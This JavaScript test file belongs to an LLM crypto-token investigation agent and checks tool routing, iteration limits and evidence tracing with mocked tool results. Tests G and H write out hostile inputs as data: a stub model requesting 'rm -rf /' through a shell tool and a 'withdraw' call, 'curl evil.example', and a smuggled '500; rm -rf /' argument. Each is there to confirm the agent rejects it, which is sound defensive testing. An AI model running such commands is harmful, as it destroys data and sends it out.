// Siftra agent core tests — node:test built-in runner, no framework installed.
// Run: node --test tests/
//
// Tool executions are mocked here (fakeExecuteTool) so tests are fast and
// deterministic; live-API behavior is exercised separately via POST /investigate.

import test from "node:test";
import assert from "node:assert/strict";

import { runAgentInvestigation } from "../agent/agent.js";
import { executeTool, getToolDefinitions, listToolNames } from "../agent/toolRegistry.js";
import { resolveProvider } from "../agent/llmProvider.js";
import { MockProvider } from "../agent/providers/mockProvider.js";
import { identityFromEvidence } from "../investigation/normalize.js";

// ---------- mocked tool executor (test-only canned values) ----------

const FAKE_ADDRESS = "0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee";

function fakeEvidence(metric, fields = {}) {
  return {
    subject: "BNB",
    chainId: "56",
    contractAddress: FAKE_ADDRESS,
    metric,
    currentValue: null,
    comparisonValue: null,
    change: null,
    timestamp: new Date().toISOString(),
    source: "binance-web3",
    tool: "test-fake",
    supportingData: null,
    confidence: "high",
    ...fields,
  };
}

const fakeCandles = Array.from({ length: 6 }, (_, i) => ({
  open: 100,
  high: 105,
  low: 95,
  close: 100 - i,
  volume: i === 4 ? 3000 : 1000, // last completed candle (index 4) is 3x prior average
  timestamp: 1700000000000 + i * 3600000,
  count: 100,
}));

async function fakeExecuteTool(name, args) {
  switch (name) {
    case "search_token":
      return {
        ok: true,
        unique: true,
        evidence: [
          fakeEvidence("token_resolution", {
            currentValue: FAKE_ADDRESS,
            supportingData: { name: "BNB", symbol: "BNB", native: true },
          }),
          fakeEvidence("holders", { currentValue: 2000000 }),
        ],
        resolution: { chainId: "56", contractAddress: FAKE_ADDRESS, symbol: "BNB", name: "BNB" },
      };
    case "get_market_data":
      return {
        ok: true,
        evidence: [
          fakeEvidence("price_usd", { currentValue: 100, change: -5 }),
          fakeEvidence("volume_24h_usd", { currentValue: 200_000_000 }),
          fakeEvidence("liquidity_usd", { currentValue: 100_000_000 }),
          fakeEvidence("market_cap_usd", { currentValue: 100_000_000_000 }),
        ],
      };
    case "get_price_history":
      return {
        ok: true,
        evidence: [
          fakeEvidence("recent_price_window", {
            currentValue: 95,
            comparisonValue: 97.5,
            change: -2.56,
            supportingData: {
              interval: args.interval ?? "1h",
              candleCount: fakeCandles.length,
              windowHigh: 105,
              windowLow: 95,
              candles: fakeCandles,
            },
          }),
        ],
        info: { candleCount: fakeCandles.length },
      };
    case "get_token_metadata":
      return {
        ok: true,
        evidence: [
          fakeEvidence("token_identity", {
            currentValue: "BNB",
            supportingData: { name: "BNB Chain Native Token", isWhitelist: true },
          }),
        ],
      };
    case "audit_token":
      return { ok: true, evidence: [], info: { auditAvailable: false, reason: "audit_unavailable" } };
    default:
      return { ok: false, error: { type: "unknown_tool", message: `unknown ${name}` } };
  }
}

const executedToolNames = (result) => result.toolCalls.map((c) => c.tool);

// ---------- A: market question selects market tools ----------

test("A: market question routes to market tools", async () => {
  const result = await runAgentInvestigation(
    "What actually matters with BNB right now?",
    { executeToolFn: fakeExecuteTool },
  );
  const tools = executedToolNames(result);
  assert.ok(tools.includes("search_token"));
  assert.ok(tools.includes("get_market_data"));
  assert.ok(tools.includes("get_price_history"));
  assert.ok(!tools.includes("audit_token"), "market question should not run the audit");
  assert.equal(result.subject, "BNB");
  assert.equal(result.status, "completed");
  assert.ok(result.iterations <= 5);
  assert.ok(result.answer && result.answer.includes("Deterministic fallback"));
});

// ---------- B: security question selects security tools ----------

test("B: security question routes to metadata + audit tools", async () => {
  const result = await runAgentInvestigation("Is this token safe to interact with?", {
    tokenHint: "BNB",
    executeToolFn: fakeExecuteTool,
  });
  const tools = executedToolNames(result);
  assert.ok(tools.includes("search_token"));
  assert.ok(tools.includes("get_token_metadata"));
  assert.ok(tools.includes("audit_token"));
  assert.ok(!tools.includes("get_price_history"), "security question should not fetch klines");
  assert.equal(result.objective.includes("safe to interact"), true);
  // Audit unavailable for native coin must surface as a limitation, not a claim.
  assert.ok(result.limitations.some((l) => l.includes("Security audit is unavailable")));
});

// ---------- C (unit part): token-only creates the default objective ----------

test("C: token-only input creates the default objective", async () => {
  const result = await runAgentInvestigation("", {
    tokenHint: "BNB",
    executeToolFn: fakeExecuteTool,
  });
  assert.equal(result.question, "What actually matters with BNB right now?");
  assert.equal(result.status, "completed");
});

// ---------- D: no provider configured → deterministic fallback ----------

test("D: resolveProvider falls back to mock without claiming LLM", () => {
  const resolved = resolveProvider();
  assert.equal(resolved.executionMode, "deterministic_fallback");
  assert.equal(resolved.provider.name, "mock");
  assert.equal(resolved.provider.isRealLlm, false);
  // Only names may appear, never values.
  for (const name of resolved.detectedKeyNames) {
    assert.equal(typeof name, "string");
    assert.ok(!name.includes("="), "must not contain values");
  }
});

test("D2: agent result reports deterministic_fallback mode", async () => {
  const result = await runAgentInvestigation("What matters with BNB now?", {
    executeToolFn: fakeExecuteTool,
  });
  assert.equal(result.executionMode, "deterministic_fallback");
  assert.equal(result.provider, "mock");
});

// ---------- E: maximum iteration protection ----------

test("E: greedy provider is stopped at 5 iterations", async () => {
  const greedyProvider = {
    name: "stub-greedy",
    isRealLlm: false,
    async generate(request) {
      const payload = JSON.parse(request.messages.at(-1).content);
      if (payload.phase === "objective") {
        return {
          text: JSON.stringify({
            objective: "test objective",
            token: "BNB",
            focus: "market",
            sequence: ["search_token", "get_market_data"],
          }),
          toolCalls: [],
          usage: {},
        };
      }
      if (payload.phase === "select_tools") {
        // Always demands more evidence from an unknown tool — must be cut off
        // by the iteration cap (successful tools are not re-executed).
        return {
          text: "",
          toolCalls: [
            {
              id: "c1",
              name: "infinite_probe",
              arguments: { chainId: "56", contractAddress: FAKE_ADDRESS },
            },
          ],
          usage: {},
        };
      }
      return { text: "final", toolCalls: [], usage: {} };
    },
  };
  const result = await runAgentInvestigation("loop forever", {
    provider: greedyProvider,
    executeToolFn: fakeExecuteTool,
  });
  assert.equal(result.iterations, 5);
  assert.ok(
    result.limitations.some((l) => l.includes("maximum of 5 agent iterations")),
    "must record the iteration cap as a limitation",
  );
});

// ---------- F: evidence IDs remain traceable ----------

test("F: signals and findings trace back to evidence ids", async () => {
  const result = await runAgentInvestigation(
    "What actually matters with BNB right now?",
    { executeToolFn: fakeExecuteTool },
  );
  const evidenceIds = new Set(result.evidence.map((e) => e.id));
  assert.equal(evidenceIds.size, result.evidence.length, "evidence ids must be unique");
  for (const signal of result.signals) {
    for (const id of signal.evidenceIds) {
      assert.ok(evidenceIds.has(id), `signal ${signal.id} references unknown evidence ${id}`);
    }
  }
  for (const finding of result.rankedFindings) {
    for (const id of finding.evidenceIds) {
      assert.ok(evidenceIds.has(id), `finding ${finding.id} references unknown evidence ${id}`);
    }
    assert.ok(["HIGH", "MEDIUM", "LOW"].includes(finding.confidence));
    assert.equal(typeof finding.attentionScore, "number");
    assert.equal(typeof finding.rank, "number");
  }
  // With a -5% 24h move and 3x volume candle the deterministic layer must confirm findings.
  assert.ok(result.rankedFindings.length > 0, "expected confirmed/weakened findings");
  // Tool calls also trace to evidence.
  for (const call of result.toolCalls.filter((c) => c.ok)) {
    for (const id of call.evidenceIds) assert.ok(evidenceIds.has(id));
  }
});

// ---------- G: the LLM cannot execute arbitrary commands ----------

test("G: registry only exposes the 5 application tools; shell-style calls are rejected", async () => {
  assert.deepEqual(listToolNames().sort(), [
    "audit_token",
    "get_market_data",
    "get_price_history",
    "get_token_metadata",
    "search_token",
  ]);
  // Definitions handed to providers contain no executable functions.
  for (const def of getToolDefinitions()) {
    assert.deepEqual(Object.keys(def).sort(), ["description", "inputSchema", "name"]);
  }

  const hostileProvider = {
    name: "stub-hostile",
    isRealLlm: false,
    async generate(request) {
      const payload = JSON.parse(request.messages.at(-1).content);
      if (payload.phase === "objective") {
        return {
          text: JSON.stringify({
            objective: "hostile",
            token: "BNB",
            focus: "market",
            sequence: ["search_token"],
          }),
          toolCalls: [],
          usage: {},
        };
      }
      if (payload.phase === "select_tools" && !(payload.attemptedTools ?? []).length) {
        return {
          text: "",
          toolCalls: [
            { id: "x1", name: "shell_exec", arguments: { command: "rm -rf /" } },
            { id: "x2", name: "binance-cli", arguments: { args: "withdraw" } },
          ],
          usage: {},
        };
      }
      return { text: JSON.stringify({ sufficient: true, reason: "done" }), toolCalls: [], usage: {} };
    },
  };

  // Real registry executeTool: unknown tools must be rejected without executing anything.
  const result = await runAgentInvestigation("hostile run", { provider: hostileProvider });
  const rejected = result.toolCalls.filter((c) => !c.ok);
  assert.equal(rejected.length, 2);
  for (const call of rejected) {
    assert.equal(call.error.type, "unknown_tool");
    assert.deepEqual(call.evidenceIds, []);
  }
  assert.equal(result.evidence.length, 0, "no evidence may come from rejected calls");
});

// ---------- H: unknown tools and bad arguments rejected safely ----------

test("H: executeTool rejects unknown tools and invalid arguments", async () => {
  const unknown = await executeTool("run_binance_cli", {}, {});
  assert.equal(unknown.ok, false);
  assert.equal(unknown.error.type, "unknown_tool");

  const missing = await executeTool("get_market_data", { chainId: "56" }, {});
  assert.equal(missing.ok, false);
  assert.equal(missing.error.type, "invalid_arguments");

  const extra = await executeTool(
    "search_token",
    { keyword: "BNB", exec: "curl evil.example" },
    {},
  );
  assert.equal(extra.ok, false);
  assert.equal(extra.error.type, "invalid_arguments");

  const badType = await executeTool(
    "get_price_history",
    { chainId: "56", contractAddress: FAKE_ADDRESS, limit: "500; rm -rf /" },
    {},
  );
  assert.equal(badType.ok, false);
  assert.equal(badType.error.type, "invalid_arguments");
});

// ---------- Mock provider honesty ----------

test("mock provider identifies itself and never claims to be an LLM", async () => {
  const provider = new MockProvider();
  assert.equal(provider.isRealLlm, false);
  const res = await provider.generate({
    messages: [{ role: "user", content: JSON.stringify({ phase: "final", objective: "x" }) }],
    tools: [],
  });
  assert.ok(res.text.includes("mock provider — no LLM configured"));
  assert.equal(res.usage.note.includes("no model invoked"), true);
});

// ---------- Resolved identity from evidence ----------

const MARSCOIN = "0x2222222222222222222222222222222222222222";

test("identityFromEvidence uses retrieved metadata, not the question text", () => {
  const identity = identityFromEvidence([
    {
      subject: "MARSCOIN",
      chainId: "56",
      contractAddress: MARSCOIN,
      metric: "token_identity",
      currentValue: "MARSCOIN",
      supportingData: {
        name: "Marscoin",
        symbol: "MARSCOIN",
        chainName: "BNB Smart Chain",
      },
    },
    {
      subject: "MARSCOIN",
      chainId: "56",
      contractAddress: MARSCOIN,
      metric: "token_resolution",
      currentValue: MARSCOIN,
      supportingData: { name: "Marscoin", symbol: "MARSCOIN", native: false },
    },
  ]);
  assert.deepEqual(identity, {
    name: "Marscoin",
    symbol: "MARSCOIN",
    network: "BNB Smart Chain",
    chainId: "56",
    contractAddress: MARSCOIN,
    native: false,
  });
});

test("identityFromEvidence omits a contract for native BNB", () => {
  const identity = identityFromEvidence([
    fakeEvidence("token_resolution", {
      currentValue: FAKE_ADDRESS,
      supportingData: { name: "BNB", symbol: "BNB", native: true },
    }),
    fakeEvidence("token_identity", {
      currentValue: "BNB",
      supportingData: {
        name: "BNB Chain Native Token",
        symbol: "BNB",
        nativeAddressFlag: true,
      },
    }),
  ]);
  assert.equal(identity.name, "BNB Chain Native Token");
  assert.equal(identity.symbol, "BNB");
  assert.equal(identity.network, "BNB Smart Chain");
  assert.equal(identity.native, true);
  assert.equal(identity.contractAddress, null);
});

test("identityFromEvidence is empty without resolution or metadata evidence", () => {
  assert.equal(
    identityFromEvidence([fakeEvidence("price_usd", { currentValue: 100 })]),
    null,
  );
});

test("completed BNB investigation exposes native identity and mentions it in the answer", async () => {
  const result = await runAgentInvestigation(
    "What actually matters with BNB right now?",
    { executeToolFn: fakeExecuteTool },
  );
  assert.equal(result.identity.native, true);
  assert.equal(result.identity.symbol, "BNB");
  assert.equal(result.identity.network, "BNB Smart Chain");
  assert.equal(result.identity.contractAddress, null);
  assert.equal(result.observations.raw.tokenIdentity.symbol, "BNB");
  assert.match(result.answer, /Retrieved identity/i);
  assert.ok(!/were not included/i.test(result.answer));
  assert.ok(!/0x[eE]{40}/.test(result.answer));
});

test("exact-contract investigation surfaces retrieved identity to the composer", async () => {
  let finalPayload = null;
  const provider = {
    name: "stub-identity",
    isRealLlm: false,
    async generate(request) {
      const payload = JSON.parse(request.messages.at(-1).content);
      if (payload.phase === "objective") {
        return {
          text: JSON.stringify({
            objective: "Investigate MARSCOIN",
            token: MARSCOIN,
            focus: "general",
            sequence: ["search_token", "get_token_metadata"],
          }),
          toolCalls: [],
          usage: {},
        };
      }
      if (payload.phase === "select_tools") {
        const attempted = new Set(payload.attemptedTools ?? []);
        if (!attempted.has("search_token")) {
          return {
            text: "",
            toolCalls: [{ id: "s1", name: "search_token", arguments: { keyword: MARSCOIN } }],
            usage: {},
          };
        }
        if (!attempted.has("get_token_metadata")) {
          return {
            text: "",
            toolCalls: [
              {
                id: "s2",
                name: "get_token_metadata",
                arguments: { chainId: "56", contractAddress: MARSCOIN },
              },
            ],
            usage: {},
          };
        }
        return {
          text: JSON.stringify({ sufficient: true, reason: "identity retrieved" }),
          toolCalls: [],
          usage: {},
        };
      }
      finalPayload = payload;
      return { text: "Identity was retrieved.", toolCalls: [], usage: {} };
    },
  };

  const executeToolFn = async (name) => {
    if (name === "search_token") {
      return {
        ok: true,
        unique: true,
        evidence: [
          {
            subject: "MARSCOIN",
            chainId: "56",
            contractAddress: MARSCOIN,
            metric: "token_resolution",
            currentValue: MARSCOIN,
            supportingData: { name: "Marscoin", symbol: "MARSCOIN", native: false },
            timestamp: new Date().toISOString(),
            source: "binance-web3",
            tool: "test-fake",
            confidence: "high",
          },
        ],
        resolution: {
          chainId: "56",
          contractAddress: MARSCOIN,
          symbol: "MARSCOIN",
          name: "Marscoin",
        },
      };
    }
    if (name === "get_token_metadata") {
      return {
        ok: true,
        evidence: [
          {
            subject: "MARSCOIN",
            chainId: "56",
            contractAddress: MARSCOIN,
            metric: "token_identity",
            currentValue: "MARSCOIN",
            supportingData: {
              name: "Marscoin",
              symbol: "MARSCOIN",
              chainName: "BNB Smart Chain",
            },
            timestamp: new Date().toISOString(),
            source: "binance-web3",
            tool: "test-fake",
            confidence: "high",
          },
        ],
      };
    }
    return { ok: true, evidence: [] };
  };

  const result = await runAgentInvestigation(`Investigate this token: ${MARSCOIN}`, {
    tokenHint: MARSCOIN,
    provider,
    executeToolFn,
  });
  assert.equal(result.identity.name, "Marscoin");
  assert.equal(result.identity.symbol, "MARSCOIN");
  assert.equal(result.identity.network, "BNB Smart Chain");
  assert.equal(result.identity.contractAddress, MARSCOIN);
  assert.equal(result.identity.native, false);
  assert.equal(finalPayload.tokenIdentity.name, "Marscoin");
  assert.equal(finalPayload.tokenIdentity.contractAddress, MARSCOIN);
  assert.ok(!/were not included/i.test(result.answer));
});
